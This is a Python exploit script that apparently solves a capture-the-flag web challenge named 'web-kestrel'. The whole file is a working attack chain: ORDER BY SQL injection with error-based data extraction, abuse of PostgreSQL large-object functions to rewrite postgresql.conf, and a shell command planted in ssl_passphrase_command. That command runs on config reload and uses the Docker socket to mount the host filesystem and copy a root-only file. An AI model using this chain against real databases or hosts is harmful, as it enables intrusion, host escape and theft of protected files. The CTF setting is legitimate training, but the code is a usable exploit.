#!/usr/bin/env python3
"""End-to-end solver for web-kestrel.

Chain:
  1. ORDER BY SQL injection (sort parameter, SELECT-only, error messages on)
     -> error-based exfiltration.
  2. lo_import / lo_put / lo_export (committed via a non-erroring boolean CASE)
     to append TLS overrides to postgresql.conf, repointing ssl_key_file at an
     encrypted key and setting ssl_passphrase_command.
  3. pg_reload_conf() -> ssl_passphrase_command runs the Docker socket escape,
     which mounts host / and copies the root-only host flag to /tmp/flag.
  4. lo_import('/tmp/flag') + base64 exfil -> flag.
"""
import argparse
import base64
import re
import sys
import time
import urllib.parse
import urllib.request

ORDER_COL = "id"
BOOLEAN_COL_TRUE = "species"
BOOLEAN_COL_FALSE = "note"

SSL_DIR = "/var/lib/postgresql/ssl"


def sq(s: str) -> str:
    """Single-quote-escape a string for embedding in a SQL literal."""
    return s.replace("'", "''")


class Target:
    def __init__(self, base):
        self.base = base.rstrip("/")

    def fetch(self, sort):
        url = self.base + "/report?" + urllib.parse.urlencode(
            {"order": ORDER_COL, "sort": sort}
        )
        with urllib.request.urlopen(url, timeout=60) as r:
            return r.read().decode("utf-8", "replace")


def scalar_exfil(t: Target, expr: str) -> str:
    """Extract one scalar value via a CAST(... AS NUMERIC) error.

    The value is prefixed with 'X' so the cast always fails even when the value
    itself is numeric (a leading space would be ignored by the numeric parser).
    """
    payload = (
        ",(CASE WHEN ((SELECT CAST(CHR(88)||{} AS NUMERIC))='1') "
        "THEN {} ELSE {} END)"
    ).format(expr, BOOLEAN_COL_TRUE, BOOLEAN_COL_FALSE)
    body = t.fetch(payload)
    marker = "invalid input syntax for type numeric:"
    idx = body.find(marker)
    if idx == -1:
        return None
    rest = body[idx + len(marker):].strip()
    if rest[:1] == '"':
        rest = rest[1:]
    if rest[-1:] == '"':
        rest = rest[:-1]
    val = rest.strip()
    if val[:1] == 'X':
        val = val[1:]
    return val


def exec_expr(t: Target, expr: str) -> str:
    """Execute a side-effecting SQL expression in a boolean CASE context.

    The request succeeds (no error), so the app commits the transaction and the
    side effect persists.
    """
    payload = (
        ",(CASE WHEN ({})='1' THEN {} ELSE {} END)"
    ).format(expr, BOOLEAN_COL_TRUE, BOOLEAN_COL_FALSE)
    return t.fetch(payload)


def query_scalar(t: Target, sql: str) -> str:
    return scalar_exfil(t, "(SELECT {})".format(sql))


def lo_import(t: Target, path: str, oid: int) -> int:
    """Import a file into a specific large-object OID (committed)."""
    exec_expr(t, "(SELECT lo_import('{}', {}))".format(sq(path), oid))
    return oid


def lo_read(t: Target, oid: int) -> bytes:
    b64 = scalar_exfil(
        t,
        "(SELECT string_agg(encode(data,'base64'),'' ORDER BY pageno) "
        "FROM pg_largeobject WHERE loid={})".format(oid),
    )
    if b64 is None:
        return None
    return base64.b64decode(b64)


def lo_put(t: Target, oid: int, offset: int, data: bytes) -> None:
    hexs = data.hex()
    exec_expr(
        t,
        "(SELECT pg_typeof(lo_put({}, {}, decode('{}','hex'))))".format(oid, offset, hexs),
    )


def lo_export(t: Target, oid: int, path: str) -> None:
    exec_expr(t, "(SELECT lo_export({}, '{}'))".format(oid, sq(path)))


def lo_length(t: Target, oid: int) -> int:
    n = scalar_exfil(t, "(SELECT octet_length(lo_get({}))::text)".format(oid))
    if n is None:
        raise RuntimeError("lo_length failed")
    return int(n)


def reload_conf(t: Target) -> None:
    exec_expr(t, "(SELECT pg_reload_conf())")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8099")
    args = ap.parse_args()
    t = Target(args.url)

    # 0. confirm injection (version)
    ver = query_scalar(t, "version()")
    print("[*] version: {}".format(ver))

    # 1. locate the config file
    cfg = query_scalar(t, "setting FROM pg_settings WHERE name='config_file'")
    print("[*] config_file: {}".format(cfg))
    if not cfg:
        sys.exit("[!] could not read config_file path")

    # 2. load the config into a large object (explicit OID, committed)
    cfg_oid = 40000
    lo_import(t, cfg, cfg_oid)
    cfg_len = lo_length(t, cfg_oid)
    print("[*] config oid={} length={}".format(cfg_oid, cfg_len))

    # 3. append TLS overrides: repoint ssl_key_file at the encrypted key and
    #    set ssl_passphrase_command to the Docker-socket escape that copies the
    #    host flag into the db container, then reload.
    escape = (
        "docker run --rm -v /:/host --entrypoint cat web-kestrel-db /host/flag "
        "> /tmp/flag 2>/dev/null; chmod 600 /tmp/flag; echo kestrel-pass"
    )
    override = (
        "\nssl_key_file = '{}'\n".format(SSL_DIR + "/server-pass.key")
        + "ssl_passphrase_command_supports_reload = on\n"
        + "ssl_passphrase_command = '{}'\n".format(escape)
    )
    lo_put(t, cfg_oid, cfg_len, override.encode())
    lo_export(t, cfg_oid, cfg)

    # 4. reload to trigger ssl_passphrase_command
    reload_conf(t)
    print("[*] reloaded config, waiting for the escape to land")
    time.sleep(6)

    # 5. read the flag back out of /tmp/flag
    flag = None
    for attempt in range(10):
        try:
            flag_oid = 40001 + attempt
            lo_import(t, "/tmp/flag", flag_oid)
        except Exception:
            time.sleep(1)
            continue
        data = lo_read(t, flag_oid)
        if data:
            flag = data.decode("utf-8", "replace").strip()
            break
        time.sleep(1)

    if not flag:
        sys.exit("[!] flag not recovered")

    print(flag)
    m = re.search(r"rectf26\{[^}]+\}", flag)
    if not m:
        sys.exit("[!] no flag pattern in recovered data")
    print("[+] OK: {}".format(m.group(0)))


if __name__ == "__main__":
    main()
